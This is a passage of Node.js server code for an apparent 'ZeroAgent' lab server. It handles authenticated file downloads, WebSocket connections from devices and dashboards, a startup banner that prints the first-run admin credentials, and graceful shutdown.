    if (fileMatch && req.method === 'GET') {
      if (!ctx) {
        return json(res, 401, { error: 'unauthorized' });
      }
      const id = safeId(decodeURIComponent(fileMatch[1]));
      if (!canAccess(ctx.user, id)) {
        return json(res, 403, { error: 'forbidden' });
      }
      const name = decodeURIComponent(fileMatch[2]);
      const bucket = url.searchParams.get('bucket') === 'wa' ? 'wa' : 'files';
      const target = store.filePath(id, name, bucket);
      if (!target) {
        return json(res, 404, { error: 'not found' });
      }
      return sendFile(res, target, {
        'Content-Disposition': `attachment; filename="${path.basename(target)}"`,
      });
    }

    if (pathname === '/favicon.ico') {
      res.writeHead(204);
      return res.end();
    }
    if (pathname === '/app.js' || pathname === '/style.css' || pathname === '/login.html') {
      return servePublic(res, pathname);
    }
    return json(res, 404, { error: 'not found' });
  } catch (err) {
    return json(res, 500, { error: String(err.message || err) });
  }
});

const wss = new WebSocketServer({ server, path: '/ws', maxPayload: 8 * 1024 * 1024 });

wss.on('connection', (ws, req) => {
  const url = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  const role = url.searchParams.get('role');
  if (role === 'device') {
    return handleDeviceSocket(ws, req, url);
  }
  if (role === 'dashboard') {
    return handleDashboardSocket(ws, req, url);
  }
  ws.close(4000, 'role required');
});

function lanAddresses() {
  const out = [];
  const nets = os.networkInterfaces();
  for (const name of Object.keys(nets)) {
    for (const net of nets[name] || []) {
      if (net.family === 'IPv4' && !net.internal) {
        out.push(net.address);
      }
    }
  }
  return out;
}

server.listen(config.PORT, config.HOST, () => {
  const lan = lanAddresses();
  console.log('');
  console.log('  ZeroAgent lab server running');
  console.log(`  Dashboard  : http://localhost:${config.PORT}/`);
  for (const ip of lan) {
    console.log(`  LAN        : http://${ip}:${config.PORT}/`);
  }
  if (config.publicBaseUrl) {
    console.log(`  Public URL : ${config.publicBaseUrl}/`);
  }
  if (users.bootstrap) {
    console.log('');
    console.log('  FIRST-RUN ADMIN ACCOUNT');
    console.log(`  username   : ${users.bootstrap.user.username}`);
    if (users.bootstrap.fromEnv) {
      console.log('  password   : (from ADMIN_PASSWORD env var)');
    } else {
      console.log(`  password   : ${users.bootstrap.password}`);
      console.log('  (change it after login; stored only as a scrypt hash)');
    }
    console.log(`  device key : ${users.bootstrap.user.deviceKey}${users.bootstrap.keyFromEnv ? '  (from ADMIN_DEVICE_KEY)' : ''}`);
  }
  if (config.ephemeralHint) {
    console.log('');
    console.log('  NOTE: Render ephemeral filesystem detected (no ZERO_DATA set).');
    console.log('  users.json / device data reset on every deploy or restart.');
    console.log('  Admin is rebuilt from ADMIN_PASSWORD + ADMIN_DEVICE_KEY, so devices');
    console.log('  can still reconnect. Attach a disk + set ZERO_DATA=/var/data for');
    console.log('  real persistence (docs/RENDER-DEPLOY.md).');
  }
  console.log('');
});

function shutdown() {
  for (const entry of devices.values()) {
    closeAudio(entry);
    try {
      if (entry.ws) {
        entry.ws.close(1001, 'server shutdown');
      }
    } catch (err) {
      /* ignore */
    }
  }
  server.close(() => process.exit(0));
  setTimeout(() => process.exit(0), 1500);
}

process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);
